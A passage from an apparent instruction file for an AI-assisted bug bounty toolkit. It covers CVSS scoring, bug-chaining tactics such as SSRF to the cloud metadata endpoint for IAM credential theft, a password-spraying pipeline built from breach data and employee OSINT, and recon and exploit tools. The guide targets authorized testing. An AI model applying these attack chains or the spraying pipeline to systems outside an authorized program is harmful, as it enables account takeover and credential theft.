ALWAYS: "An attacker can [exact action] by [exact method]"
```

If you can't write a concrete statement → you don't have a bug yet.

### Report Persistence Rule

Every report-writing session must leave a complete finding folder on disk:
```
findings/<target>-<bug-class>/
  ├── hackerone-report.md       # or bugcrowd-report.md / intigriti-report.md / immunefi-report.md
  ├── submission-notes.md       # final checklist, references, caveats
  └── evidence/                 # screenshots, curl output, response bodies
```

---

## 12. CVSS 3.1 SCORING REFERENCE

### Metric Quick Guide

| What you have | Metric | Value |
|---------------|--------|-------|
| Exploitable over internet | AV | Network (N) |
| No special timing or race | AC | Low (L) |
| Free account needed | PR | Low (L) |
| No login needed | PR | None (N) |
| Admin needed | PR | High (H) |
| No victim action | UI | None (N) |
| Victim must click | UI | Required (R) |
| Reads all data | C | High (H) |
| Reads some data | C | Low (L) |
| Modifies all data | I | High (H) |
| Crashes service | A | High (H) |
| Affects only app | S | Unchanged (U) |
| Affects browser/OS/cloud | S | Changed (C) |

### Typical Scores by Bug Class

| Finding | Score | Severity | Vector |
|---------|-------|----------|--------|
| IDOR read PII, any user, auth required | 6.5 | Medium | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N |
| IDOR write/delete, any user | 7.5 | High | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N |
| Auth bypass → admin panel | 9.8 | Critical | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H |
| Stored XSS → cookie theft | 8.8 | High | AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N |
| SQLi → full DB dump | 8.6 | High | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N |
| SSRF → cloud metadata | 9.1 | Critical | AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N |
| Race → double spend | 7.5 | High | AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N |
| GraphQL auth bypass | 8.7 | High | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N |
| JWT none algorithm | 9.1 | Critical | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H |

---

## 13. SEVERITY DECISION GUIDE

### Critical (P1)
- Full account takeover of any user without interaction
- Remote code execution
- SQLi with ability to dump/modify entire DB
- Auth bypass to admin panel
- SSRF to cloud metadata → IAM credentials exfil

### High (P2)
- Mass PII exposure (email, phone, SSN, payment data)
- Privilege escalation from user to admin
- SSRF reaching internal services (data returned)
- Stored XSS executing for all users of sensitive feature
- Payment bypass / financial loss without limit

### Medium (P3)
- IDOR on specific user's non-critical data
- XSS on low-sensitivity page requiring victim interaction
- CSRF on important but non-critical action
- Rate limit bypass on OTP (with effort demonstrated)

### Low (P4)
- Information disclosure (non-sensitive, no PII)
- Clickjacking on sensitive action WITH working PoC
- CORS on limited data

### Severity Self-Assessment

Each YES raises severity:
```
1. Exposes PII / health / financial data of other users?        → +1 severity
2. Allows account takeover or privilege escalation?             → +2 severity
3. Requires ZERO user interaction from victim?                  → +1 severity
4. Affects ALL users (not specific condition)?                  → +1 severity
5. Remotely exploitable with no internal network access?        → baseline for High+
```

---

## 14. A→B BUG SIGNAL METHOD (CLUSTER HUNTING)

**When you find bug A, systematically hunt for B and C nearby.** Single bugs pay. Chains pay 3-10x more.

### Known A→B→C Chains

| Bug A (Signal) | Hunt for Bug B | Escalate to C |
|----------------|----------------|---------------|
| IDOR (read) | PUT/DELETE on same endpoint | Full account data manipulation |
| SSRF (any) | Cloud metadata 169.254.169.254 | IAM credential exfil → RCE |
| XSS (stored) | Check if HttpOnly is set on session cookie | Session hijack → ATO |
| Open redirect | OAuth redirect_uri accepts your domain | Auth code theft → ATO |
| S3 bucket listing | Enumerate JS bundles | OAuth client_secret → OAuth chain |
| Rate limit bypass | OTP brute force | Account takeover |
| GraphQL introspection | Missing field-level auth | Mass PII exfil |
| Debug endpoint | Leaked environment variables | Cloud credential → infra access |
| CORS reflects origin | Test with credentials: include | Credentialed data theft |
| Host header injection | Password reset poisoning | ATO via reset link |

### Cluster Hunt Protocol (6 Steps)
1. **CONFIRM A** — Verify bug A is real with an HTTP request
2. **MAP SIBLINGS** — Find all endpoints in the same controller/module/API group
3. **TEST SIBLINGS** — Apply the same bug pattern to every sibling
4. **CHAIN** — If sibling has different bug class, try combining A + B
5. **QUANTIFY** — "Affects N users" / "exposes $X value" / "N records"
6. **REPORT** — One report per chain (not per bug). Chains pay more.

---

## 15. CREDENTIAL ATTACK PIPELINE

### When to Run

Run as a parallel branch to web vuln hunting:
```
/recon ──┬──▶ /hunt (web vuln scan)         ──┐
         │                                     ├──▶ /validate ──▶ /report
         └──▶ /wordlist-gen → ... → /spray  ──┘
```

**Run when:** Target has discoverable login endpoint, program explicitly permits credential testing.
**Skip when:** Program lists credential testing as out-of-scope, SSO-only, aggressive rate limiting.
**KILL signals:** No login surface, WAF on auth endpoints, active red-team program, no clean wordlist.

### The 4-Stage Pipeline

```
/wordlist-gen (company words) → /breach-check (rank by HIBP) → /osint-employees (real usernames) → /spray (live attempts)
```

### Stage 1 — Wordlist Generation

- Crawls target website, applies hashcat rules to mutate
- Default mode `balanced` with `best66` rules
- Default filter `strict` drops API tokens, CSS selectors from wordlist
- Output: typically 50k-500k candidates

### Stage 2 — Breach Check

- HIBP k-anonymity (first 5 chars of SHA-1), free, no API key
- Sweet spot: 1-1000 breach count — prioritize these
- Skip: >1M counts (generic passwords)
- Standard filter: `--max-count 1000000`

### Stage 3 — OSINT Employees

- `theHarvester` (search engines + CT logs) → `username-anarchy` permutations
- Default: no LinkedIn scraping, no paid OSINT
- Opt-in: `--with-linkedin` (check program policy first)

### Stage 4 — Spray

**Hard guards (no override without `--i-understand`):**
1. Typed-hostname confirmation — defeats wrong-target slips
2. Lockout warning — calculates per-user failed attempts vs thresholds
3. Audit log JSONL — passwords logged as SHA-256 prefix only, never plaintext
4. Spray order — `pass[i] × all_users` per round (each user sees at most 1 failed attempt per round)

**Default rate-limit:** `--delay 1800 --jitter 60` (30 min/round + ±60s)

**Legal guardrails:**
1. Program policy MUST explicitly allow credential testing
2. Wordlist must NOT contain plaintext breach data
3. Stop on first hit by default
4. Report lockout impact immediately if it happens

### Chain Pattern: Spray → Authenticated Hunt

```
/spray finds valid creds → Re-run /hunt with session → Authenticated /hunt finds P1/P2 IDOR → Chain report
```

The spray-only finding alone is usually rejected. The chain is what pays.

---

## 16. KILL FAST RULES

The goal is to QUICKLY disqualify bad leads so you hunt real bugs:

1. **5-minute rule**: If you can't fill in Q1's template in 5 minutes → move on
2. **Precondition count**: More than 2 preconditions simultaneously required → kill it
3. **Impact test**: "What does attacker walk away with?" — if nothing tangible → kill it
4. **Admin bypass**: "Admin can do X" is NEVER a bug → kill it immediately
5. **Design doc test**: If it's documented behavior → kill it immediately
6. **Rabbit hole signal**: 30+ min on Q6 with no reproducible PoC → kill it

---

## 17. ANTI-PATTERNS THAT LOSE MONEY

```
Writing a report before confirming the bug exists (most common)
Submitting theoretical impact without proof
"The API returns more fields than necessary" (sensitivity matters)
Chaining A+B into one report when they're separate bugs (two separate payouts)
Reporting B saying "similar to A in my other report" — fresh Gate 0 for every bug
Overclaiming severity — triagers trust you less next time
Under-describing impact — triager doesn't understand why it matters
Program hopping — stick with one target minimum 2 weeks / 30 hours
Tool-only hunting — automation finds duplicates. Manual testing finds unique bugs.
No goal — "just looking around" = wasted time. Always Define first.
```

---

## 18. TARGET SCORING — GO / NO-GO

Score before spending time. **Skip if score < 4.**

| Criterion | Points |
|-----------|--------|
| Max bounty >= $5K | +2 |
| Large user base (>100K) or handles money | +2 |
| Program launched < 60 days ago | +2 |
| Complex features: API, OAuth, file upload, GraphQL | +1 |
| Recent code/feature changes (GitHub, changelog) | +1 |
| Private program (less competition) | +1 |
| Tech stack you know | +1 |
| Source code available | +1 |
| Prior disclosed reports to study | +1 |

**< 4:** Skip
**4-5:** Only if nothing better
**6-8:** Good — spend 1-3 days
**>= 9:** Excellent — spend up to 1 week

### Pre-Dive Hard Kill Signals
1. Max bounty < $500 → not worth your time
2. All recent reports are N/A or duplicate → hunters saturated it
3. Scope is only a static marketing page → no attack surface
4. Company < 5 employees with no revenue → won't pay
5. Explicitly excludes your planned bug class in rules

---

## 19. SESSION DISCIPLINE

### Session End Checklist
- [ ] Save all Burp/Caido project files
- [ ] Record any "weird but not yet exploitable" behaviors (future gadgets)
- [ ] Update notes with failed attempts (don't re-test with same techniques)
- [ ] Log findings with `/remember`

### Non-Linear Navigation Quick Reference

| I'm stuck because... | Go to... |
|----------------------|----------|
| Can't find any subdomains | Phase 1: Try different recon sources, Google Dorks |
| Found subdomain but don't know what to test | Phase 2: Map the app, download JS, understand auth |
| Testing but nothing works | Phase 3: Switch vuln class (20-min rotation rule) |
| Found a bug but impact is low | Phase 4: Escalation paths or gadget chaining |
| WAF/CSP/403 blocking payload | `/bypass-403` → fingerprint WAF → `waf_encoder.py` variants → kill if 5 min |
| Stuck 45+ min on one param | STOP. Rabbit hole. Move to next endpoint. |
| New API endpoint discovered | Return to Phase 2: map it before attacking |
| Found one bug | A→B signal: same dev made more mistakes. Hunt 20 min for siblings. |

### 20-Minute Rotation Clock

Every 20 minutes ask: **"Am I making progress?"**
- Yes → Continue
- No → Rotate to: endpoint → subdomain → vuln class → target
- Been on same target 2+ weeks with no findings → Consider switching program

### Pre-Hunt Mental Checklist
- [ ] I know the app's core business model
- [ ] I've used the app as a real user for 15+ minutes
- [ ] I know the tech stack (language, framework, auth system, caching)
- [ ] I've read at least 3 disclosed reports for this program
- [ ] I have 2 test accounts ready (attacker + victim)
- [ ] I've defined my primary target: ONE crown jewel I'm hunting for today

---

## 20. COMMON N/A KILL SIGNALS

| Finding | Kill Signal |
|---------|-------------|
| Reflected XSS | CSP blocks execution; no session access; `Content-Security-Policy` header present |
| SSRF — DNS callback only | Interactsh/Collaborator got DNS ping but no HTTP reply with internal content |
| IDOR — own data only | User ID in response matches your own test account |
| SQLi — error message only | Got DB error string but no actual table rows returned |
| CORS wildcard `*` | `Access-Control-Allow-Credentials: true` absent; credentialed request returns 403 |
| Rate limit missing — non-critical | Endpoint handles search, contact form, or sits behind Cloudflare |
| Nuclei `info` template match | Template severity is `info`; no CVE PoC executed |
| Open redirect alone | No OAuth `redirect_uri` parameter; no auth code in redirected URL |
| Auth bypass — admin precondition | "Admin can do X on behalf of user" — attacker must already be admin |
| XSS via `alert(document.domain)` | PoC shows domain popup only; no `document.cookie` exfil |

**Decision rule:** if your finding matches a kill signal → classify as `[INFORMATIONAL]`, do **not** run validation, move on.

---

## 21. DOWNGRADE COUNTERS

| Program Says | Counter With |
|-------------|--------------|
| "Requires authentication" | "Attacker needs only a free account — no special role or permission" |
| "Limited impact" | "Affects [N] users / exposes [PII type] / $[amount] at risk" |
| "Already known" | "Show me the report number — I searched hacktivity and found none" |
| "By design" | "Show me the documentation stating this is intended behavior" |
| "Low CVSS" | "CVSS doesn't capture business impact — attacker can extract [X] in [Y] minutes" |
| "Not exploitable" | "Here is the exact response showing victim's data returned to attacker session" |
| "Requires free account" | "This vulnerability does not require any special privileges" |
| PII exposed | "The exposed data includes [PII type], which is subject to GDPR requirements" |
| Manual exploitation | "An attacker can automate this with a simple loop — all [N] records in minutes" |
| External attack | "This is exploitable externally without network access to any internal system" |

---

## 22. TOOLS REFERENCE

### Recon Phase

| Tool | Use |
|------|-----|
| `subfinder` | Passive subdomain enumeration (multi-source) |
| `assetfinder` | Additional passive subdomain source |
| `chaos` (API) | ProjectDiscovery's DNS database |
| `crt.sh` | Certificate transparency logs |
| `dnsx` | DNS resolution |
| `httpx` | Live host probing + tech detection |
| `katana` | Active URL crawling (JS-rendered) |
| `waybackurls` | Historical URLs from archive |
| `gau` | Known URLs (getallurls) |
| `nuclei` | Template-based vulnerability scanner |
| `naabu` | Fast port scanning |
| `trufflehog` | Secret scanning (only-verified mode) |
| `SecretFinder` | API keys/tokens in JS bundles |

### Mapping Phase

| Tool | Use |
|------|-----|
| `arjun` | Hidden parameter discovery |
| `paramspider` | URL parameter mining |
| `kiterunner` | API endpoint brute force |
| `jsluice` | JS/TS analysis |
| `gf` | Grep patterns (xss, sqli, ssrf, redirect, idor, lfi, rce) |
| `ffuf -ac` | Fuzzing with auto-calibration |

### Discovery Phase

| Tool | Use |
|------|-----|
| `kxss` | Filter reflective parameters |
| `dalfox` | XSS scanning (reflective params only) |
| `ghauri` | Modern blind SQLi |
| `interactsh-client` | OOB callback listener (SSRF/XXE/RCE) |
| `wafw00f` / `whatwaf` | WAF fingerprinting |
| `sqlmap` | SQL injection (advanced) |
| `XSStrike` | Advanced XSS scanner |

### Exploit Phase

| Tool | Use |
|------|-----|
| `byp4xx` / `nomore403` | 403 bypass techniques |
| `subzy` | Subdomain takeover (CNAME check) |
| `s3scanner` | S3 bucket permission testing |
| `trufflehog --only-verified` | Only verified working keys |
| `waf_encoder.py` | WAF bypass payload encoding |
| `multipart_mutator.py` | Multipart parser confusion |

### AI-Assisted Hunting

Use AI as a second analyst, not as the authority:
1. Decompose the feature — actors, assets, trust boundaries, state transitions
2. Generate sibling paths — versioned endpoints, mobile routes, legacy APIs
3. Build a role matrix — anonymous, user A, user B, stale session, admin
4. Ask for developer shortcuts — where a tired dev would skip a check
5. Ask for chains — if A is real, what B and C sit next to it?
6. Turn ideas into requests — every suggestion must become a concrete HTTP experiment

**High-signal prompts:**
- "Given this endpoint and feature, list the 10 most likely trust-boundary mistakes."
- "What sibling endpoints, methods, or roles should I test next?"
- "Which bug class would a rushed implementation likely miss here?"
- "What does the smallest proof request look like?"
- "What would make this become a real report instead of a scanner hit?"

---

## FINAL REMINDER

> **N/A hurts your validity ratio. Informative is neutral. Only submit what passes all 7 questions.**
>
> **Never use "could potentially" or "may allow." Prove it works or drop it.**
>
> **One wrong answer = STOP. Kill it. Move on.**

---

*End of Instructions — v1.0 — Compiled from BugHunter Toolkit (shuvonsec/claude-bug-bounty)*
